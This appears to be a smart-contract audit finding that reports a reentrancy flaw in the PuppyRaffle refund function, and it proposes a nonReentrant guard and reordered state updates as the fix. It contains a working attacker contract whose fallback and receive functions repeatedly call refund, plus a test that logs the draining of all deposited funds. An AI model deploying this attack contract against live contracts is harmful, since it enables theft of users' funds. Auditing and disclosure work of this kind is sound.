## [H-1]  Users funds got steal by an attacker with Reentrancy Attack
<hr>

**Impact:**
- Impact: HIGH
- Severity: HIGH
- LikelyHood: HIGH
<hr>

**Proof-of-Concept:** here is the Proof of `PuppyRaffle::refund` function, that how attacker take benefit of external call `payable(msg.sender).sendValue(entranceFee);` execute before the state change or update by this `players[playerIndex] = address(0);` function:

```solidity
function testReentrancyRefund() public {
        address[] memory players = new address[](4);
        players[0] = playerOne;
        players[1] = playerTwo;
        players[2] = playerThree;
        players[3] = playerFour;
        puppyRaffle.enterRaffle{value: entranceFee * 4}(players);
        
        ReentrancyAttack attackerContract = new ReentrancyAttack(puppyRaffle);
        address attackUser = makeAddr("attackUser");
        vm.deal(attackUser, 1 ether);

        uint256 StartattckcontractBalance = address(attackerContract).balance;
        uint256 StartingPuppyraffleBalance = address(puppyRaffle).balance;

        vm.prank(attackUser);
        attackerContract.attack{value: entranceFee}();

        console.log("Attacker contract balance:", StartattckcontractBalance);
        console.log("PuppyRaffle balance:", StartingPuppyraffleBalance);
        console.log("Attacker contract balance after attack:", address(attackerContract).balance);
        console.log("PuppyRaffle balance after attack:", address(puppyRaffle).balance);
    }
```
Here is the full attacker contract who call by `testReentrancyRefund()` test script:
```solidity
contract ReentrancyAttack {
    PuppyRaffle puppyRaffle;

    uint256 entranceFee;
    uint256 attackerIndex;

    constructor(PuppyRaffle _puppyRaffle) {
        puppyRaffle = _puppyRaffle;
        entranceFee = puppyRaffle.entranceFee();
    }

    function attack() external payable {
        address[] memory players = new address[](1);
        players[0] = address(this);
        puppyRaffle.enterRaffle{value: entranceFee}(players);
        attackerIndex = puppyRaffle.getActivePlayerIndex(address(this));
        puppyRaffle.refund(attackerIndex);

    }

    fallback() external payable {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }
    }

    receive() external payable {
        if (address(puppyRaffle).balance >= entranceFee) {
            puppyRaffle.refund(attackerIndex);
        }
    }
}

```
<hr>

**This is how Attacker steal all the funds:**

- Attacker contract balance: 0
- PuppyRaffle balance: 4000000000000000000 [4e18]

- Attacker contract balance after attack: 5000000000000000000 [5e18] (Here, 1 ether is from attacker here and then remaining 4 ether from users who deposited.)
- PuppyRaffle balance after attack: 0
<hr>

**Recommended Mitigation:**
In `PuppyRaffle.sol` a function `PuppyRaffle::refund` in this function I notice that the external call `payable(msg.sender).sendValue(entranceFee);` was execute before the state change `players[playerIndex] = address(0);`. So here we can do that we put this state update code line `players[playerIndex] = address(0);`, where this state update code line run before the external call `payable(msg.sender).sendValue(entranceFee);` reaches. Some changes I recommend to add or modify this function:

```Diff

+ bool private locked = false;

+ modifier nonReentrant() {
+        require(!locked, "Reentrancy!");
+        locked = true;
+        _;
+        locked = false;
+    }
.
.
.
    // put modifier "nonReentrant" for only one execution of this function can happen at a time (per transaction call stack)
    function refund(uint256 playerIndex) public nonReentrant {

        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

        //State update before external call - FIRST ✅
        players[playerIndex] = address(0);

        //execute after the state update - SECOND ✅
        payable(msg.sender).sendValue(entranceFee);

        emit RaffleRefunded(playerAddress);
    }

```